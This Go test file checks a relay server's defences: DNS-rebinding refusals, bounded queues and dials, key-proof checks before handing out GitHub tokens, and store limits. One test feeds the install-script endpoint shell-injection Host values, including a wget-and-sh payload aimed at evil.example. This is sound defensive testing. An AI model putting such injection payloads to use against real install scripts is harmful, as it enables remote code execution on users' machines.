package server

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/coder/websocket"

	"github.com/andyjmorgan/outpost/internal/host/wire"
	sc "github.com/andyjmorgan/outpost/internal/securechannel"
)

// hosted sends a request to srv as if it had been made to another name: what a page does once
// the name it was loaded from points at this computer (DNS rebinding).
func hosted(t *testing.T, method, url, host string, header map[string]string, body string) (int, string) {
	t.Helper()
	req, _ := http.NewRequest(method, url, strings.NewReader(body))
	req.Host = host
	for k, v := range header {
		req.Header.Set(k, v)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	out, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, string(out)
}

// The development server has no sign-in, so it answers only requests made to this computer's
// own name. A page on a name rebound to 127.0.0.1 sends matching Host and Origin headers; it is
// refused all the same, for reads, tickets and sockets as well as writes.
func TestDevModeRefusesOtherHostNames(t *testing.T) {
	srv := httptest.NewServer((&Server{Auth: DevAuth{}, Devices: &MemoryStore{}, AutoEnrol: true}).Handler())
	t.Cleanup(srv.Close)
	port := srv.URL[strings.LastIndex(srv.URL, ":"):]
	for _, host := range []string{"attacker.example" + port, "attacker.example", "127.0.0.1.attacker.example" + port, "localhost.attacker.example" + port, "192.168.1.10" + port} {
		with := map[string]string{"Content-Type": "application/json", "Origin": "http://" + host}
		for _, c := range []struct{ method, path, body string }{
			{"GET", "/api/v1/hosts", ""},
			{"POST", "/api/v2/ws-ticket", `{}`},
			{"PUT", "/api/v1/preferences", `{"quiet":false}`},
			{"GET", "/api/v2/clients/connect", ""},
			{"GET", "/api/v1/hosts/connect", ""},
		} {
			if code, _ := hosted(t, c.method, srv.URL+c.path, host, with, c.body); code != http.StatusForbidden {
				t.Errorf("%s %s as %q: %d, want 403", c.method, c.path, host, code)
			}
			// And with no Origin at all, as a rebound page's plain GET would arrive.
			if code, _ := hosted(t, c.method, srv.URL+c.path, host, map[string]string{"Content-Type": "application/json"}, c.body); code != http.StatusForbidden {
				t.Errorf("%s %s as %q with no Origin: %d, want 403", c.method, c.path, host, code)
			}
		}
	}
	for _, host := range []string{"127.0.0.1" + port, "localhost" + port, "LOCALHOST" + port, "[::1]" + port} {
		with := map[string]string{"Content-Type": "application/json", "Origin": "http://" + host}
		if code, _ := hosted(t, "GET", srv.URL+"/api/v1/hosts", host, with, ""); code != http.StatusOK {
			t.Errorf("hosts as %q: %d, want 200", host, code)
		}
	}
}

// Signed-in servers answer under whatever name they are deployed at: the check is the
// development server's alone.
func TestSignedInServerAnswersUnderItsOwnName(t *testing.T) {
	h := newHarness(t)
	req, _ := http.NewRequest("GET", h.srv.URL+"/api/v1/hosts", nil)
	req.Host = "outpost.example"
	req.Header.Set("Authorization", "Bearer web:alice")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("hosts under a deployed name: %d", resp.StatusCode)
	}
}

// The install script names the server it came from, and people pipe it to a shell. A Host
// header that is more than a name or an address never reaches the script.
func TestInstallScriptRefusesAHostAShellWouldRun(t *testing.T) {
	srv := httptest.NewServer((&AgentReleases{Dir: t.TempDir()}).Handler())
	t.Cleanup(srv.Close)
	for _, path := range []string{"/install.sh", "/install.ps1"} {
		for _, host := range []string{
			"x$(wget$IFS'evil.example';sh$IFS'index.html')",
			"x`id`", "x;id", `x"; id; "`, "x'y", "x$HOME", "x(y)", "-x", "x-",
		} {
			code, body := hosted(t, "GET", srv.URL+path, host, nil, "")
			if code == http.StatusOK || strings.Contains(body, "SERVER=") || strings.Contains(body, "$Server") {
				t.Errorf("%s Host %q: %d\n%s", path, host, code, body)
			}
		}
	}
	for host, origin := range map[string]string{
		"outpost.example":      "https://outpost.example",
		"outpost.example:8443": "https://outpost.example:8443",
		"127.0.0.1:8080":       "http://127.0.0.1:8080",
		"localhost:8080":       "http://localhost:8080",
		"[::1]:8080":           "http://[::1]:8080",
		"10.0.0.5":             "https://10.0.0.5",
	} {
		code, body := hosted(t, "GET", srv.URL+"/install.sh", host, nil, "")
		if code != http.StatusOK || !strings.Contains(body, `SERVER="`+origin+`"`+"\n") {
			t.Errorf("install.sh Host %q: %d, want %s in\n%.200s", host, code, origin, body)
		}
		code, body = hosted(t, "GET", srv.URL+"/install.ps1", host, nil, "")
		if code != http.StatusOK || !strings.Contains(body, "$Server = '"+origin+"'\n") {
			t.Errorf("install.ps1 Host %q: %d, want %s in\n%.200s", host, code, origin, body)
		}
	}
}

// A client that reads nothing holds a bounded amount of the relay's memory: its queue is full
// by size long before it is full by count, and what was refused or written is no longer counted.
func TestAClientQueueIsBoundedBySize(t *testing.T) {
	c := &clientConn{out: make(chan []byte, clientQueue), done: make(chan struct{})}
	frame := make([]byte, frameLimit)
	taken := 0
	for c.enqueue(frame) {
		if taken++; taken > clientQueue {
			t.Fatal("the queue never filled")
		}
	}
	if got := int64(taken) * frameLimit; got > clientQueueBytes || got < clientQueueBytes-frameLimit {
		t.Fatalf("a silent client was sent %d bytes before its channel closed; the bound is %d", got, clientQueueBytes)
	}
	if c.queued.Load() != int64(taken)*frameLimit {
		t.Fatalf("a refused frame stayed counted: %d", c.queued.Load())
	}
	// Small frames still fill it by count.
	small := &clientConn{out: make(chan []byte, clientQueue), done: make(chan struct{})}
	n := 0
	for small.enqueue([]byte{1}) {
		n++
	}
	if n != clientQueue || small.queued.Load() != clientQueue {
		t.Fatalf("small frames: %d taken, %d bytes counted", n, small.queued.Load())
	}
	// A frame larger than the whole bound still goes to an empty queue rather than never.
	big := &clientConn{out: make(chan []byte, clientQueue), done: make(chan struct{})}
	if !big.enqueue(make([]byte, clientQueueBytes+1)) || big.enqueue([]byte{1}) {
		t.Fatal("an empty queue takes one frame of any size, and then no more")
	}
}

// heldRoutes is a store whose lookup of one machine waits until it is let go, as a slow
// database would have it wait.
type heldRoutes struct {
	*MemoryStore
	target  string
	lookups atomic.Int32
	hold    chan struct{}
}

func (s *heldRoutes) Route(ctx context.Context, id string) (*Route, error) {
	if id == s.target {
		s.lookups.Add(1)
		select {
		case <-s.hold:
		case <-ctx.Done():
		}
	}
	return s.MemoryStore.Route(ctx, id)
}

// eventually waits for what to hold.
func eventually(t *testing.T, what string, ok func() bool) {
	t.Helper()
	for deadline := time.Now().Add(5 * time.Second); !ok(); time.Sleep(5 * time.Millisecond) {
		if time.Now().After(deadline) {
			t.Fatalf("never: %s", what)
		}
	}
}

// One machine's socket can have only so many dials open or looking for their target. A machine
// that sends dial frames as fast as it can, closing each as it goes, is refused past that many:
// it does not start a goroutine and a lookup for every frame.
func TestAMachineCanOnlyDialSoManyAtOnce(t *testing.T) {
	const dials = 5 * hostDials
	for _, closing := range []bool{false, true} {
		name := "dialling"
		if closing {
			name = "dialling and closing"
		}
		t.Run(name, func(t *testing.T) {
			store := &heldRoutes{MemoryStore: &MemoryStore{}, target: "elsewhere", hold: make(chan struct{})}
			// The account's meter of refused dials is off: this is the bound on dials under way.
			s := &Server{Auth: tokenAuth{}, Devices: store, SiblingAccess: true, ProveTimeout: 2 * time.Second, RefusedDials: -1}
			srv := httptest.NewServer(s.Handler())
			t.Cleanup(srv.Close)
			r := &dirRig{t, s, store.MemoryStore, &harness{t, srv}}
			r.enrol("alice", "box1")
			h := startRelayHost(t, r, "alice", "box1")
			for i := range uint32(dials) {
				h.dial(sc.DialBit|(i+1), "elsewhere")
				if closing {
					h.sendFrame(sc.DialBit|(i+1), sc.KindClose, nil)
				}
			}
			// Everything past the bound is refused while the first lookups are still out.
			for range dials - hostDials {
				if ch, kind, reason := h.frame(t); kind != sc.KindClose || string(reason) != sc.ReasonTooManyChannels {
					t.Fatalf("channel %d: kind %d %q, want a refusal", ch&^sc.DialBit, kind, reason)
				}
			}
			if got := store.lookups.Load(); got != hostDials {
				t.Fatalf("%d dial frames started %d lookups; the bound is %d", dials, got, hostDials)
			}
			h.noFrame(t, 50*time.Millisecond)
			close(store.hold)
			if !closing {
				for range hostDials {
					if _, kind, reason := h.frame(t); kind != sc.KindClose || string(reason) != sc.ReasonTargetOffline {
						t.Fatalf("a dial within the bound: kind %d %q", kind, reason)
					}
				}
			}
			// The places come back once the dials have ended.
			c := r.conn("box1")
			eventually(t, "the dials ended", func() bool {
				c.mu.Lock()
				defer c.mu.Unlock()
				return len(c.links) == 0 && c.dialing.Load() == 0
			})
			h.dial(sc.DialBit|(dials+1), "elsewhere")
			if _, kind, reason := h.frame(t); kind != sc.KindClose || string(reason) != sc.ReasonTargetOffline {
				t.Fatalf("a dial after the others ended: kind %d %q", kind, reason)
			}
		})
	}
}

// A machine can be dialled by only so many others at once.
func TestAMachineIsDialledOnlySoOften(t *testing.T) {
	h := &hostConn{clients: map[uint32]*clientConn{}}
	for i := range hostClients {
		if !h.addLink(&link{host: h}, 0) {
			t.Fatalf("link %d was refused", i)
		}
	}
	if h.addLink(&link{host: h}, 0) {
		t.Fatalf("link %d was taken", hostClients+1)
	}
	// Those dialled to it do not use up the ones it may dial.
	if !h.addLink(&link{host: h}, sc.DialBit|1) {
		t.Fatal("its own dial was refused")
	}
}

// One machine's socket has only so many github.list requests waiting on GitHub at once.
func TestAMachinesGitHubListingsAreBounded(t *testing.T) {
	const asked = 3 * hostLists
	var reached atomic.Int32
	hold := make(chan struct{})
	gh := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		reached.Add(1)
		select {
		case <-hold:
		case <-r.Context().Done():
		}
		w.Write([]byte(`[]`))
	}))
	t.Cleanup(gh.Close)
	t.Cleanup(func() { close(hold) })
	store := &MemoryStore{}
	if err := store.SetGitHubAccount(context.Background(), "alice", &GitHubAccount{Token: "t"}); err != nil {
		t.Fatal(err)
	}
	s := &Server{Auth: tokenAuth{}, Devices: store, Features: Features{FeatureGitHub: true}, GitHub: &GitHub{API: gh.URL}}
	srv := httptest.NewServer(s.Handler())
	t.Cleanup(srv.Close)
	r := &dirRig{t, s, store, &harness{t, srv}}
	r.enrol("alice", "box1")
	h := startRelayHost(t, r, "alice", "box1")
	for i := range asked {
		h.send(&wire.Message{JSONRPC: wire.Version, ID: json.RawMessage(fmt.Sprint(i + 1)), Method: wire.MethodGithubList, Params: json.RawMessage(`{"kind":"repos"}`)})
	}
	for range asked - hostLists {
		select {
		case msg := <-h.replies:
			if msg.Error == nil || msg.Error.Code != 429 {
				t.Fatalf("a listing past the bound: %+v %s", msg.Error, msg.Result)
			}
		case <-time.After(5 * time.Second):
			t.Fatal("a listing past the bound was not refused")
		}
	}
	eventually(t, "the listings within the bound reached GitHub", func() bool { return reached.Load() == hostLists })
	select {
	case msg := <-h.replies:
		t.Fatalf("an answer while GitHub had not answered: %+v %s", msg.Error, msg.Result)
	case <-time.After(50 * time.Millisecond):
	}
	if got := reached.Load(); got != hostLists {
		t.Fatalf("%d listings reached GitHub at once; the bound is %d", got, hostLists)
	}
}

// Only the connection that speaks for a machine is handed the account's GitHub token and
// listings and may change the machine's wakes: the one this process holds for it, with its key
// proved. Not one that has not proved a key, and not one waiting to take a live machine over.
func TestOnlyAProvenConnectionIsServed(t *testing.T) {
	gh := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { w.Write([]byte(`[]`)) }))
	t.Cleanup(gh.Close)
	store := &MemoryStore{}
	expires := time.Now().Add(time.Hour)
	if err := store.SetGitHubAccount(context.Background(), "alice", &GitHubAccount{Token: "gho_alice", ExpiresAt: &expires}); err != nil {
		t.Fatal(err)
	}
	s := &Server{Auth: tokenAuth{}, Devices: store, Features: Features{FeatureGitHub: true}, GitHub: &GitHub{API: gh.URL}, ProveTimeout: time.Second}
	srv := httptest.NewServer(s.Handler())
	t.Cleanup(srv.Close)
	r := &dirRig{t, s, store, &harness{t, srv}}
	r.enrol("alice", "box1", "box2", "old")
	wakeID := wire.NewUUID()
	requests := [][2]string{
		{wire.MethodGithubToken, `{}`},
		{wire.MethodGithubList, `{"kind":"repos"}`},
		{wire.MethodHostWakeSet, `{"id":"` + wakeID + `","at":"2020-01-01T00:00:00Z"}`},
		{wire.MethodHostWakeClear, `{"id":"` + wakeID + `"}`},
	}
	// served sends each request on a connection and wants each answered.
	served := func(what string, h *relayHost) {
		t.Helper()
		for _, req := range requests {
			msg := h.ask(t, req[0], req[1])
			if msg.Error != nil || (req[0] == wire.MethodGithubToken && !strings.Contains(string(msg.Result), "gho_alice")) {
				t.Fatalf("%s, %s: %+v %s", what, req[0], msg.Error, msg.Result)
			}
		}
	}
	// refused wants each refused, with nothing of the account's in the answer and no wake set.
	refused := func(what string, h *relayHost, device string) {
		t.Helper()
		for _, req := range requests {
			msg := h.ask(t, req[0], req[1])
			if msg.Error == nil || msg.Error.Code != 403 || strings.Contains(string(msg.Result), "gho_alice") {
				t.Fatalf("%s, %s: %+v %s", what, req[0], msg.Error, msg.Result)
			}
		}
		if ids, _ := store.dueWakes(context.Background(), "alice", device, time.Now()); len(ids) != 0 {
			t.Fatalf("%s set a wake: %v", what, ids)
		}
	}
	proof := func(id string, want int32) {
		t.Helper()
		eventually(t, fmt.Sprintf("%s's proof came to %d", id, want), func() bool {
			c := r.conn(id)
			return c != nil && c.proof.Load() == want
		})
	}

	// A connection that holds the device and has not proved a key: while it may still, and
	// once its time to is up.
	unproven := startRelayHostWith(t, r, "alice", "box2", newKey(t), answerSilent)
	refused("an unproven connection", unproven, "box2")
	proof("box2", proofFailed)
	refused("a connection that failed to prove", unproven, "box2")

	// The proven connection is served.
	key := newKey(t)
	h := startRelayHostWith(t, r, "alice", "box1", key, answerGood)
	served("the proven connection", h)

	// A second connection of the same device waits to prove the key the live one holds. Until
	// it has, it is served nothing.
	refused("a connection waiting to prove", startRelayHostWith(t, r, "alice", "box1", newKey(t), answerSilent), "box1")

	// An agent from before host.prove is served as it always was, for a device that has never
	// proved a key.
	old := startRelayHostWith(t, r, "alice", "old", newKey(t), answerUnsupported)
	proof("old", proofUnsupported)
	served("an agent that cannot prove, for a device with no key", old)

	// Once a device has proved a key, a connection that says it cannot prove one is not
	// believed: with the machine offline, another with its id and a token of the account's
	// would otherwise be handed the GitHub token without showing any key.
	h.ws.CloseNow()
	eventually(t, "box1 went offline", func() bool { return r.conn("box1") == nil })
	downgraded := startRelayHostWith(t, r, "alice", "box1", newKey(t), answerUnsupported)
	proof("box1", proofUnsupported)
	refused("a connection that cannot prove, for a device with a key", downgraded, "box1")
}

// A machine that says it is ready for wakes before its proof is in is sent the due ones once
// it is; one that never proves a key is never told them.
func TestWakesGoToAMachineOnceItHasProved(t *testing.T) {
	r := newDirRig(t, nil)
	r.enrol("alice", "box1", "box2")
	due := wire.NewUUID()
	for _, id := range []string{"box1", "box2"} {
		if err := r.store.putWake(context.Background(), "alice", id, wake{ID: due, At: time.Now().Add(-time.Minute)}); err != nil {
			t.Fatal(err)
		}
	}
	ready := `{"jsonrpc":"2.0","method":"host.wake.ready","params":{}}`
	ping := `{"jsonrpc":"2.0","id":"p","method":"host.ping","params":{}}`
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()

	// Unproven: ready, then two pings (wakes are looked for at each). Both pongs come back and
	// no wake before the second.
	unproven, _ := r.h.host("host:alice", "box2")
	for _, text := range []string{ready, ping, ping} {
		if err := unproven.Write(ctx, websocket.MessageText, []byte(text)); err != nil {
			t.Fatal(err)
		}
	}
	for pongs := 0; pongs < 2; {
		_, data, err := unproven.Read(ctx)
		if err != nil {
			t.Fatal(err)
		}
		var msg wire.Message
		json.Unmarshal(data, &msg)
		if msg.Method == wire.MethodHostWakeDue {
			t.Fatalf("an unproven connection was told the device's wakes: %s", data)
		}
		if msg.Method == "" {
			pongs++
		}
	}

	// Ready first, proof second: the wake arrives when the proof is in, not at the next ping.
	ws, _, err := dialHost(t, r.h.srv.URL, "host:alice", "box1")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ws.CloseNow() })
	if err := ws.Write(ctx, websocket.MessageText, []byte(ready)); err != nil {
		t.Fatal(err)
	}
	key, f := newKey(t), &fakeHost{ws: ws}
	for {
		_, data, err := ws.Read(ctx)
		if err != nil {
			t.Fatalf("no wake after proving: %v", err)
		}
		var msg wire.Message
		json.Unmarshal(data, &msg)
		switch msg.Method {
		case wire.MethodHostProve:
			f.prove(&msg, "alice", "box1", key, answerGood)
		case wire.MethodHostWakeDue:
			if !strings.Contains(string(msg.Params), due) {
				t.Fatalf("the wake: %s", msg.Params)
			}
			return
		}
	}
}

// ticketAs buys a socket ticket with token, as a client that says it is of clientType.
func (h *harness) ticketAs(token, clientType string) string {
	h.t.Helper()
	req, _ := http.NewRequest("POST", h.srv.URL+sc.TicketPath, nil)
	req.Header.Set("Authorization", "Bearer "+token)
	if clientType != "" {
		req.Header.Set("X-Outpost-Client", clientType)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		h.t.Fatal(err)
	}
	defer resp.Body.Close()
	var out struct{ Ticket string }
	if resp.StatusCode != 200 || json.NewDecoder(resp.Body).Decode(&out) != nil || out.Ticket == "" {
		h.t.Fatalf("ticket for %s: %d", token, resp.StatusCode)
	}
	return out.Ticket
}

// The GitHub listings take any client's token, as the MCP service forwards them. A client that
// is not the account's own app is answered only while the account allows Outpost MCP: a token
// the person gave some other client does not list their private repositories with MCP off.
func TestGitHubListingsNeedMCPFromAnotherClient(t *testing.T) {
	var reached atomic.Int32
	gh := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		reached.Add(1)
		switch r.URL.Path {
		case "/user/repos":
			json.NewEncoder(w).Encode([]apiRepo{{FullName: "alice/secret", DefaultBranch: "main", Private: true}})
		default:
			w.Write([]byte(`[{"name":"main"}]`))
		}
	}))
	t.Cleanup(gh.Close)
	store := &MemoryStore{}
	if err := store.SetGitHubAccount(context.Background(), "alice", &GitHubAccount{Token: "t"}); err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer((&Server{Auth: appAuth{}, Devices: store, Features: Features{FeatureGitHub: true}, GitHub: &GitHub{API: gh.URL}}).Handler())
	t.Cleanup(srv.Close)
	h := &harness{t, srv}
	paths := []string{"/api/v1/github/repos", "/api/v1/github/branches?repo=alice/secret"}
	listed := func(token string, want int) {
		t.Helper()
		for _, path := range paths {
			code, body := h.do("GET", path, token, "")
			if code != want || (want != 200 && strings.Contains(body, "secret")) || (want == 200 && !strings.Contains(body, "alice/secret")) {
				t.Fatalf("%s as %s: %d %s, want %d", path, token, code, body, want)
			}
		}
	}
	// MCP is off until the person turns it on: another client is refused before GitHub is asked.
	listed("app:alice", http.StatusForbidden)
	if reached.Load() != 0 {
		t.Fatalf("GitHub was asked %d times for a client that was refused", reached.Load())
	}
	// The account's own app lists whatever the setting.
	listed("web:alice", 200)
	if code, _ := h.do("PUT", "/api/v1/preferences", "web:alice", `{"mcp":true}`); code != 200 {
		t.Fatalf("allowing MCP: %d", code)
	}
	listed("app:alice", 200)
	// Another account's setting is not this one's.
	if err := store.SetGitHubAccount(context.Background(), "bob", &GitHubAccount{Token: "t"}); err != nil {
		t.Fatal(err)
	}
	listed("app:bob", http.StatusForbidden)
	if code, _ := h.do("PUT", "/api/v1/preferences", "web:alice", `{"mcp":false}`); code != 200 {
		t.Fatalf("turning MCP off: %d", code)
	}
	listed("app:alice", http.StatusForbidden)
	listed("web:alice", 200)
}

// Only a socket opened by the account's own app says a person may be looking, and holds a
// phone alert back. A client holding any other token of the account (what the MCP service
// forwards) is "other", whatever it says it is when it buys the ticket or opens the socket.
func TestOnlyTheAccountsAppHoldsAlertsBack(t *testing.T) {
	store := &MemoryStore{}
	s := &Server{Auth: appAuth{}, Devices: store}
	srv := httptest.NewServer(s.Handler())
	t.Cleanup(func() { srv.CloseClientConnections(); srv.Close(); s.Close() })
	h := &harness{t, srv}
	r := &dirRig{t, s, store, h}
	r.enrol("alice", "machine")
	if _, code := h.host("host:alice", "machine"); code != 101 {
		t.Fatal(code)
	}
	// The upgrade can reach the client before the handler registers the host connection.
	eventually(t, "the machine registered", func() bool { return r.conn("machine") != nil })
	machine := r.conn("machine")
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	// open opens a socket as a client of the kind it claims to be, at the ticket and at the
	// upgrade, and dials the machine on it. It returns how to close it.
	open := func(token, claim string) func() {
		t.Helper()
		ticket := h.ticketAs(token, claim)
		opts := &websocket.DialOptions{HTTPHeader: http.Header{"X-Outpost-Client": {claim}}}
		c, _, err := websocket.Dial(ctx, muxURL(srv.URL, ticket), opts)
		if err != nil {
			t.Fatal(err)
		}
		if err := c.Write(ctx, websocket.MessageBinary, append([]byte{0, 0, 0, 1, sc.KindDial}, `{"host":"machine"}`...)); err != nil {
			t.Fatal(err)
		}
		return func() { c.CloseNow() }
	}
	// kinds are the kinds of the clients attached to the machine now.
	kinds := func() []string {
		machine.mu.Lock()
		defer machine.mu.Unlock()
		var out []string
		for _, c := range machine.clients {
			out = append(out, c.clientType)
		}
		return out
	}
	for _, c := range []struct {
		token, claim string
		want         string
		holds        bool
	}{
		{"web:alice", "ios", "ios", true},
		{"web:alice", "browser", "browser", true},
		{"app:alice", "ios", "other", false},
		{"app:alice", "browser", "other", false},
	} {
		what := fmt.Sprintf("%s claiming %s", c.token, c.claim)
		shut := open(c.token, c.claim)
		eventually(t, what+" attached", func() bool { return len(kinds()) == 1 })
		if got := kinds()[0]; got != c.want {
			t.Errorf("%s is counted as %q, want %q", what, got, c.want)
		}
		if held := !pushing(s, machine); held != c.holds {
			t.Errorf("%s: alert held back %t, want %t", what, held, c.holds)
		}
		if owners := s.appOwners(); (len(owners) == 1) != c.holds {
			t.Errorf("%s: the processes are told an app is open for %v", what, owners)
		}
		shut()
		eventually(t, what+" detached", func() bool { return len(kinds()) == 0 })
	}
	// A ticket stored by a server from before this carries the kind its buyer claimed and no
	// more; it is redeemed as it always was.
	if err := store.NewTicket(ctx, []byte("old"), "alice", "ios", ticketTTL); err != nil {
		t.Fatal(err)
	}
	if owner, kind, ok, err := store.SpendTicket(ctx, []byte("old")); err != nil || !ok || owner != "alice" || kind != "ios" {
		t.Fatalf("an older ticket: %q %q %t %v", owner, kind, ok, err)
	}
}

// An account can enrol only so many machines, and a machine keep only so many wakes: a host
// token cannot be used to fill the store.
func TestTheStoreKeepsOnlySoMuchOfOneAccount(t *testing.T) {
	t.Run("memory", func(t *testing.T) { checkStoreBounds(t, &MemoryStore{}) })
	t.Run("postgres", func(t *testing.T) { checkStoreBounds(t, openTestPostgres(t)) })
}

func checkStoreBounds(t *testing.T, store DeviceStore) {
	ctx := context.Background()
	owner, other := "bounds-"+randomHex(5), "bounds-"+randomHex(5)
	id := func(o string, i int) string { return fmt.Sprintf("%s-%d", o, i) }
	for i := range maxDevices {
		if err := store.Enrol(ctx, Device{ID: id(owner, i), Owner: owner}); err != nil {
			t.Fatalf("machine %d: %v", i+1, err)
		}
	}
	if err := store.Enrol(ctx, Device{ID: id(owner, maxDevices), Owner: owner}); err != ErrTooManyDevices {
		t.Fatalf("machine %d: %v", maxDevices+1, err)
	}
	// One already enrolled enrols again, another account is not held to this one's count, and
	// removing one makes room.
	if err := store.Enrol(ctx, Device{ID: id(owner, 0), Owner: owner, Name: "again"}); err != nil {
		t.Fatalf("enrolling a machine again at the bound: %v", err)
	}
	if err := store.Enrol(ctx, Device{ID: id(other, 0), Owner: other}); err != nil {
		t.Fatalf("another account's machine: %v", err)
	}
	if found, err := store.Remove(ctx, owner, id(owner, 1)); err != nil || !found {
		t.Fatalf("removing one: %t %v", found, err)
	}
	if err := store.Enrol(ctx, Device{ID: id(owner, maxDevices), Owner: owner}); err != nil {
		t.Fatalf("a machine after one was removed: %v", err)
	}

	device := id(owner, 0)
	at := time.Now().Add(time.Hour)
	wakes := make([]string, maxWakes+1)
	for i := range wakes {
		wakes[i] = wire.NewUUID()
	}
	for i, w := range wakes[:maxWakes] {
		if err := store.putWake(ctx, owner, device, wake{ID: w, At: at}); err != nil {
			t.Fatalf("wake %d: %v", i+1, err)
		}
	}
	if err := store.putWake(ctx, owner, device, wake{ID: wakes[maxWakes], At: at}); err != errTooManyWakes {
		t.Fatalf("wake %d: %v", maxWakes+1, err)
	}
	// One it has moves, another machine's count is its own, and clearing one makes room.
	if err := store.putWake(ctx, owner, device, wake{ID: wakes[0], At: time.Now().Add(-time.Minute)}); err != nil {
		t.Fatalf("moving a wake at the bound: %v", err)
	}
	if due, err := store.dueWakes(ctx, owner, device, time.Now()); err != nil || len(due) != 1 || due[0] != wakes[0] {
		t.Fatalf("the moved wake: %v %v", due, err)
	}
	if err := store.putWake(ctx, owner, id(owner, 2), wake{ID: wakes[maxWakes], At: at}); err != nil {
		t.Fatalf("another machine's wake: %v", err)
	}
	if err := store.clearWake(ctx, owner, device, wakes[1]); err != nil {
		t.Fatal(err)
	}
	if err := store.putWake(ctx, owner, device, wake{ID: wakes[maxWakes], At: at}); err != nil {
		t.Fatalf("a wake after one was cleared: %v", err)
	}
}

// The refusals say what to do about them.
func TestTheBoundsAreSaidPlainly(t *testing.T) {
	r := newDirRig(t, nil)
	for i := range maxDevices {
		r.enrol("alice", fmt.Sprintf("box%d", i))
	}
	code, body := r.h.do("POST", "/api/v1/devices/enrol", "host:alice", `{"deviceId":"one-too-many"}`)
	if code != http.StatusConflict || !strings.Contains(body, fmt.Sprintf("already has %d machines", maxDevices)) {
		t.Fatalf("one machine too many: %d %s", code, body)
	}
	if code, _ := r.h.do("POST", "/api/v1/devices/enrol", "host:alice", `{"deviceId":"box0","name":"renamed"}`); code != 200 {
		t.Fatalf("enrolling a machine again at the bound: %d", code)
	}
	h := startRelayHost(t, r, "alice", "box0")
	for i := range maxWakes {
		if err := r.store.putWake(context.Background(), "alice", "box0", wake{ID: wire.NewUUID(), At: time.Now().Add(time.Hour)}); err != nil {
			t.Fatalf("wake %d: %v", i, err)
		}
	}
	msg := h.ask(t, wire.MethodHostWakeSet, `{"id":"`+wire.NewUUID()+`","at":"2030-01-01T00:00:00Z"}`)
	if msg.Error == nil || msg.Error.Code != 429 || !strings.Contains(msg.Error.Message, fmt.Sprintf("%d wakes", maxWakes)) {
		t.Fatalf("one wake too many: %+v %s", msg.Error, msg.Result)
	}
}
